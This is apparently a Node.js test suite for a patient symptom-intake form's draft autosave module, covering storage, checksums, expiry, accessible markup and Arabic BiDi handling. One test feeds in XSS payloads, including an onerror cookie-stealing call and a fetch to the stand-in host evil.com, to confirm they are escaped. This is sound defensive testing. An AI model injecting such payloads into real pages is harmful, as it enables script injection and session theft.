/**
 * HealthVibe — Clinical Reporting Platform & Patient Mobile Experience
 * Test Suite #135: Doctolib™ Symptom Intake & Real-Time Draft Autosave
 * 
 * Benchmark: Doctolib (Doctolib™ Clinical Intake & Real-Time Draft Protection Standard)
 * Priority: P2 High Priority | Product / Frontend | Frontend Implementation
 * 
 * Verifies:
 * 1.  DOC-AS-01: Module exports all constants, calculation helpers, storage engines, and renderers.
 * 2.  DOC-AS-02: Storage engine fallback handles in-memory storage seamlessly in Node.js / headless environments.
 * 3.  DOC-AS-03: saveDraft serializes form data, stamps ISO timestamp, and attaches cryptographic checksum.
 * 4.  DOC-AS-04: calculateChecksum generates deterministic DOC-CHK- hashes and detects data tampering.
 * 5.  DOC-AS-05: loadDraft successfully retrieves saved draft, validates checksum, and confirms integrity.
 * 6.  DOC-AS-06: Draft expiration logic (isDraftExpired): expired drafts (>48h) are automatically pruned.
 * 7.  DOC-AS-07: clearDraft removes saved draft completely from storage.
 * 8.  DOC-AS-08: renderAutosaveBadge produces accessible markup across all 5 states (idle, saving, saved, restored, error).
 * 9.  DOC-AS-09: renderDraftRestorationBanner renders recovery alert with resume & discard action buttons.
 * 10. DOC-AS-10: renderSymptomIntakeForm outputs all form fields with minimum 48x48px touch targets.
 * 11. DOC-AS-11: BiDi isolation (<bdi>) isolates timestamps, numbers, and ratings to prevent RTL numeric reversal.
 * 12. DOC-AS-12: Strict Anti-XSS sanitization: malicious payloads in inputs and notes are 100% neutralized.
 * 13. DOC-AS-13: Responsive CSS verification in app/styles.css (.doctolib-autosave-container, touch targets, mobile media query).
 * 14. DOC-AS-14: Automated accessibility & usability audit (auditAutosaveUI) achieves 100% compliant score.
 * 
 * Environment: Node.js (Compatible with Node v8.11.1 ES5/ES6, no optional chaining or nullish coalescing)
 */

var assert = require("assert");
var fs = require("fs");
var path = require("path");

var DoctolibAutosaveUI = require("../app/modules/patient/doctolib-autosave-ui.js");

var passCount = 0;
var failCount = 0;

function runTest(testName, fn) {
  try {
    fn();
    console.log("  ✓ PASS: " + testName);
    passCount++;
  } catch (err) {
    console.error("  ✗ FAIL: " + testName);
    console.error("    " + err.message);
    if (err.stack) {
      console.error(err.stack.split("\n").slice(0, 3).join("\n"));
    }
    failCount++;
  }
}

console.log("===============================================================================");
console.log("  TEST SUITE #135: DOCTOLIB™ SYMPTOM INTAKE DRAFT AUTOSAVE — FRONTEND");
console.log("===============================================================================\n");

// ---------------------------------------------------------------------------
// TEST 1: DOC-AS-01
// ---------------------------------------------------------------------------
runTest("DOC-AS-01: Module exports all constants, calculation helpers, storage engines, and renderers", function () {
  assert.ok(DoctolibAutosaveUI, "DoctolibAutosaveUI must be exported");
  assert.ok(DoctolibAutosaveUI.STORAGE_KEY, "Must export STORAGE_KEY");
  assert.ok(Array.isArray(DoctolibAutosaveUI.COMMON_SYMPTOM_TAGS), "Must export COMMON_SYMPTOM_TAGS array");
  assert.ok(Array.isArray(DoctolibAutosaveUI.DURATION_OPTIONS), "Must export DURATION_OPTIONS array");
  assert.strictEqual(typeof DoctolibAutosaveUI.saveDraft, "function", "saveDraft must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.loadDraft, "function", "loadDraft must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.clearDraft, "function", "clearDraft must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.calculateChecksum, "function", "calculateChecksum must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.renderAutosaveBadge, "function", "renderAutosaveBadge must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.renderDraftRestorationBanner, "function", "renderDraftRestorationBanner must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.renderSymptomIntakeForm, "function", "renderSymptomIntakeForm must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.renderDoctolibAutosaveShowcase, "function", "renderDoctolibAutosaveShowcase must be a function");
  assert.strictEqual(typeof DoctolibAutosaveUI.auditAutosaveUI, "function", "auditAutosaveUI must be a function");
});

// ---------------------------------------------------------------------------
// TEST 2: DOC-AS-02
// ---------------------------------------------------------------------------
runTest("DOC-AS-02: Storage engine fallback handles in-memory storage seamlessly in Node.js / headless", function () {
  var storage = DoctolibAutosaveUI.getStorageEngine();
  assert.ok(storage, "Storage engine must be returned");
  assert.strictEqual(typeof storage.getItem, "function");
  assert.strictEqual(typeof storage.setItem, "function");
  assert.strictEqual(typeof storage.removeItem, "function");

  storage.setItem("test_key", "test_value");
  assert.strictEqual(storage.getItem("test_key"), "test_value");
  storage.removeItem("test_key");
  assert.strictEqual(storage.getItem("test_key"), null);
});

// ---------------------------------------------------------------------------
// TEST 3: DOC-AS-03
// ---------------------------------------------------------------------------
runTest("DOC-AS-03: saveDraft serializes form data, stamps ISO timestamp, and attaches cryptographic checksum", function () {
  var sampleData = {
    chiefComplaint: "سعال جاف مستمر منذ 3 أيام مع ألم خفيف في القفص الصدري",
    duration: "1_to_3_days",
    severity: 7,
    symptoms: ["dry_cough", "chest_tightness"],
    additionalNotes: "يستخدم بخاخ فينتولين عند الحاجة",
    step: 1
  };

  var res = DoctolibAutosaveUI.saveDraft(sampleData);
  assert.strictEqual(res.success, true, "saveDraft must succeed");
  assert.ok(res.checksum.indexOf("DOC-CHK-") === 0, "Checksum must start with DOC-CHK-");
  assert.ok(res.savedAt, "Must provide savedAt timestamp");
  assert.strictEqual(res.payload.data.chiefComplaint, sampleData.chiefComplaint);
  assert.strictEqual(res.payload.data.severity, 7);
});

// ---------------------------------------------------------------------------
// TEST 4: DOC-AS-04
// ---------------------------------------------------------------------------
runTest("DOC-AS-04: calculateChecksum generates deterministic DOC-CHK- hashes and detects data tampering", function () {
  var obj1 = { chiefComplaint: "ضيق تنفس حاد", severity: 8 };
  var obj2 = { chiefComplaint: "ضيق تنفس حاد", severity: 8 };
  var obj3 = { chiefComplaint: "ضيق تنفس حاد", severity: 9 }; // Tampered

  var chk1 = DoctolibAutosaveUI.calculateChecksum(obj1);
  var chk2 = DoctolibAutosaveUI.calculateChecksum(obj2);
  var chk3 = DoctolibAutosaveUI.calculateChecksum(obj3);

  assert.strictEqual(chk1, chk2, "Identical data must produce identical checksums");
  assert.notStrictEqual(chk1, chk3, "Altered data must produce different checksums");
});

// ---------------------------------------------------------------------------
// TEST 5: DOC-AS-05
// ---------------------------------------------------------------------------
runTest("DOC-AS-05: loadDraft successfully retrieves saved draft, validates checksum, and confirms integrity", function () {
  var mockStorage = {};
  var storageEngine = {
    getItem: function (k) { return mockStorage[k] || null; },
    setItem: function (k, v) { mockStorage[k] = v; },
    removeItem: function (k) { delete mockStorage[k]; }
  };

  var testData = {
    chiefComplaint: "ألم في الصدر مع ضيق تنفس ليلي",
    duration: "4_to_7_days",
    severity: 6,
    symptoms: ["dyspnea", "chest_tightness"],
    additionalNotes: "بدون حمى"
  };

  DoctolibAutosaveUI.saveDraft(testData, { storage: storageEngine });
  var loaded = DoctolibAutosaveUI.loadDraft({ storage: storageEngine });

  assert.ok(loaded, "Draft must be loaded");
  assert.strictEqual(loaded.data.chiefComplaint, testData.chiefComplaint);
  assert.strictEqual(loaded.data.severity, 6);
  assert.strictEqual(loaded.data.symptoms.length, 2);
  assert.strictEqual(loaded.corrupted, undefined);
});

// ---------------------------------------------------------------------------
// TEST 6: DOC-AS-06
// ---------------------------------------------------------------------------
runTest("DOC-AS-06: Draft expiration logic (isDraftExpired): expired drafts (>48h) are automatically pruned", function () {
  var now = new Date();
  var recentIso = new Date(now.getTime() - (2 * 60 * 60 * 1000)).toISOString(); // 2 hours ago
  var expiredIso = new Date(now.getTime() - (50 * 60 * 60 * 1000)).toISOString(); // 50 hours ago (>48h)

  assert.strictEqual(DoctolibAutosaveUI.isDraftExpired(recentIso, 48), false, "2h old draft is not expired");
  assert.strictEqual(DoctolibAutosaveUI.isDraftExpired(expiredIso, 48), true, "50h old draft must be expired");

  var mockStorage = {};
  var storageEngine = {
    getItem: function (k) { return mockStorage[k] || null; },
    setItem: function (k, v) { mockStorage[k] = v; },
    removeItem: function (k) { delete mockStorage[k]; }
  };

  // Save with expired timestamp
  DoctolibAutosaveUI.saveDraft({ chiefComplaint: "old" }, { storage: storageEngine, timestamp: expiredIso });
  var loaded = DoctolibAutosaveUI.loadDraft({ storage: storageEngine, maxHours: 48 });
  assert.strictEqual(loaded, null, "Expired draft must return null and be pruned from storage");
  assert.strictEqual(storageEngine.getItem(DoctolibAutosaveUI.STORAGE_KEY), null, "Storage key must be cleared");
});

// ---------------------------------------------------------------------------
// TEST 7: DOC-AS-07
// ---------------------------------------------------------------------------
runTest("DOC-AS-07: clearDraft removes saved draft completely from storage", function () {
  var mockStorage = {};
  var storageEngine = {
    getItem: function (k) { return mockStorage[k] || null; },
    setItem: function (k, v) { mockStorage[k] = v; },
    removeItem: function (k) { delete mockStorage[k]; }
  };

  DoctolibAutosaveUI.saveDraft({ chiefComplaint: "test clear" }, { storage: storageEngine });
  assert.ok(storageEngine.getItem(DoctolibAutosaveUI.STORAGE_KEY), "Draft exists");

  var clearRes = DoctolibAutosaveUI.clearDraft({ storage: storageEngine });
  assert.strictEqual(clearRes.success, true);
  assert.strictEqual(storageEngine.getItem(DoctolibAutosaveUI.STORAGE_KEY), null, "Must be removed");
});

// ---------------------------------------------------------------------------
// TEST 8: DOC-AS-08
// ---------------------------------------------------------------------------
runTest("DOC-AS-08: renderAutosaveBadge produces accessible markup across all 5 states (idle, saving, saved, restored, error)", function () {
  var states = ["idle", "saving", "saved", "restored", "error"];
  var sampleTime = "2026-11-04T12:04:15.000Z";

  states.forEach(function (st) {
    var htmlAr = DoctolibAutosaveUI.renderAutosaveBadge(st, { lang: "ar", timestamp: sampleTime });
    assert.ok(htmlAr.indexOf('role="status"') !== -1, "Must contain role='status' in " + st);
    assert.ok(htmlAr.indexOf('aria-live="polite"') !== -1, "Must contain aria-live='polite' in " + st);
    assert.ok(htmlAr.indexOf("doctolib-status-" + st) !== -1, "Must include status class in " + st);

    var htmlEn = DoctolibAutosaveUI.renderAutosaveBadge(st, { lang: "en", timestamp: sampleTime });
    assert.ok(htmlEn.indexOf('role="status"') !== -1);
    assert.ok(htmlEn.indexOf("doctolib-status-" + st) !== -1);
  });
});

// ---------------------------------------------------------------------------
// TEST 9: DOC-AS-09
// ---------------------------------------------------------------------------
runTest("DOC-AS-09: renderDraftRestorationBanner renders recovery alert with resume & discard action buttons", function () {
  var draft = {
    timestamp: "2026-11-04T10:30:00.000Z",
    data: {
      chiefComplaint: "سعال مزمن وصعوبة في التنفس",
      severity: 6
    }
  };

  var bannerAr = DoctolibAutosaveUI.renderDraftRestorationBanner(draft, { lang: "ar" });
  assert.ok(bannerAr.indexOf("doctolib-draft-banner") !== -1, "Must render banner container");
  assert.ok(bannerAr.indexOf('role="region"') !== -1, "Must have role='region'");
  assert.ok(bannerAr.indexOf("btnResumeDraft") !== -1, "Must have resume draft button");
  assert.ok(bannerAr.indexOf("btnDiscardDraft") !== -1, "Must have discard draft button");
  assert.ok(bannerAr.indexOf("استكمال المسودة") !== -1, "Must include Arabic resume label");

  var bannerEn = DoctolibAutosaveUI.renderDraftRestorationBanner(draft, { lang: "en" });
  assert.ok(bannerEn.indexOf("Resume Draft") !== -1, "Must include English resume label");
  assert.ok(bannerEn.indexOf("Start Fresh") !== -1, "Must include English discard label");
});

// ---------------------------------------------------------------------------
// TEST 10: DOC-AS-10
// ---------------------------------------------------------------------------
runTest("DOC-AS-10: renderSymptomIntakeForm outputs all form fields with minimum 48x48px touch targets", function () {
  var formHtml = DoctolibAutosaveUI.renderSymptomIntakeForm({
    chiefComplaint: "ألم بالصدر",
    duration: "1_to_3_days",
    severity: 5,
    symptoms: ["dry_cough"]
  }, { lang: "ar" });

  assert.ok(formHtml.indexOf('id="docChiefComplaint"') !== -1, "Must include chief complaint input");
  assert.ok(formHtml.indexOf('name="doctolib_duration"') !== -1, "Must include duration radio options");
  assert.ok(formHtml.indexOf('id="docSeverityRange"') !== -1, "Must include severity slider");
  assert.ok(formHtml.indexOf('data-symptom-id="dry_cough"') !== -1, "Must include symptom tags");
  assert.ok(formHtml.indexOf('id="docAdditionalNotes"') !== -1, "Must include additional notes");
  assert.ok(formHtml.indexOf("doctolib-touch-target") !== -1, "Must apply touch target classes (min 48px)");
  assert.ok(formHtml.indexOf('id="btnProceedToTriage"') !== -1, "Must include primary submit CTA");
});

// ---------------------------------------------------------------------------
// TEST 11: DOC-AS-11
// ---------------------------------------------------------------------------
runTest("DOC-AS-11: BiDi isolation (<bdi>) isolates timestamps, numbers, and ratings to prevent RTL numeric reversal", function () {
  var showcaseAr = DoctolibAutosaveUI.renderDoctolibAutosaveShowcase({ lang: "ar" });
  assert.ok(showcaseAr.indexOf('<bdi class="doctolib-bidi">') !== -1, "Arabic layout must isolate numbers in <bdi>");

  var badgeSaved = DoctolibAutosaveUI.renderAutosaveBadge("saved", { lang: "ar", timestamp: "2026-11-04T12:00:00.000Z" });
  assert.ok(badgeSaved.indexOf("<bdi") !== -1, "Timestamp in saved badge must be isolated in <bdi>");
});

// ---------------------------------------------------------------------------
// TEST 12: DOC-AS-12
// ---------------------------------------------------------------------------
runTest("DOC-AS-12: Strict Anti-XSS sanitization: malicious payloads in inputs and notes are 100% neutralized", function () {
  var maliciousDraft = {
    timestamp: "2026-11-04T12:00:00.000Z",
    data: {
      chiefComplaint: '<script>alert("XSS")</script><img src="x" onerror="stealCookie()">',
      additionalNotes: '"><script>fetch("evil.com")</script>'
    }
  };

  var renderedForm = DoctolibAutosaveUI.renderSymptomIntakeForm(maliciousDraft.data, { lang: "ar" });
  assert.strictEqual(renderedForm.indexOf("<script>"), -1, "Script tags must not be unescaped");
  assert.strictEqual(renderedForm.indexOf('onerror="stealCookie()"'), -1, "Event handlers must be sanitized");
  assert.ok(renderedForm.indexOf("&lt;script&gt;") !== -1, "Script tags must be converted to HTML entities");

  var bannerHtml = DoctolibAutosaveUI.renderDraftRestorationBanner(maliciousDraft, { lang: "ar" });
  assert.strictEqual(bannerHtml.indexOf("<script>"), -1, "Banner must sanitize snippet");
});

// ---------------------------------------------------------------------------
// TEST 13: DOC-AS-13
// ---------------------------------------------------------------------------
runTest("DOC-AS-13: Responsive CSS verification in app/styles.css (.doctolib-autosave-container, touch targets, mobile media query)", function () {
  var stylesPath = path.join(__dirname, "../app/styles.css");
  assert.ok(fs.existsSync(stylesPath), "app/styles.css must exist");
  var css = fs.readFileSync(stylesPath, "utf8");

  assert.ok(css.indexOf(".doctolib-autosave-container") !== -1, "CSS must define .doctolib-autosave-container");
  assert.ok(css.indexOf(".doctolib-autosave-badge") !== -1, "CSS must define .doctolib-autosave-badge");
  assert.ok(css.indexOf(".doctolib-touch-target") !== -1, "CSS must define .doctolib-touch-target");
  assert.ok(css.indexOf("min-height: 48px") !== -1, "CSS must enforce min-height 48px");
  assert.ok(css.indexOf(".doctolib-draft-banner") !== -1, "CSS must define .doctolib-draft-banner");
  assert.ok(css.indexOf("@media (max-width: 640px)") !== -1, "CSS must include mobile breakpoint");
});

// ---------------------------------------------------------------------------
// TEST 14: DOC-AS-14
// ---------------------------------------------------------------------------
runTest("DOC-AS-14: Automated accessibility & usability audit (auditAutosaveUI) achieves 100% compliant score", function () {
  var showcase = DoctolibAutosaveUI.renderDoctolibAutosaveShowcase({ lang: "ar" });
  var audit = DoctolibAutosaveUI.auditAutosaveUI(showcase);

  assert.strictEqual(audit.isCompliant, true, "Showcase must pass accessibility audit 100%");
  assert.strictEqual(audit.score, 100, "Audit score must be 100");
  assert.strictEqual(audit.failures.length, 0, "There must be zero audit failures");
  assert.ok(audit.passedChecks.indexOf("ARIA_STATUS_ROLE_PRESENT") !== -1);
  assert.ok(audit.passedChecks.indexOf("ARIA_LIVE_POLITE_PRESENT") !== -1);
  assert.ok(audit.passedChecks.indexOf("BIDI_ISOLATION_PRESENT") !== -1);
  assert.ok(audit.passedChecks.indexOf("TOUCH_TARGET_CLASSES_PRESENT") !== -1);
  assert.ok(audit.passedChecks.indexOf("ANTI_XSS_SECURE") !== -1);
  assert.ok(audit.passedChecks.indexOf("DOCTOLIB_BRANDING_PRESENT") !== -1);
});

console.log("\n-------------------------------------------------------------------------------");
console.log("  HealthVibe Autosave Drafts UI Tests Completed: " + passCount + " / " + (passCount + failCount) + " passed.");
console.log("===============================================================================\n");

if (failCount > 0) {
  process.exit(1);
} else {
  console.log("  ALL DOCTOLIB AUTOSAVE DRAFT TESTS PASSED (100%).\n");
}

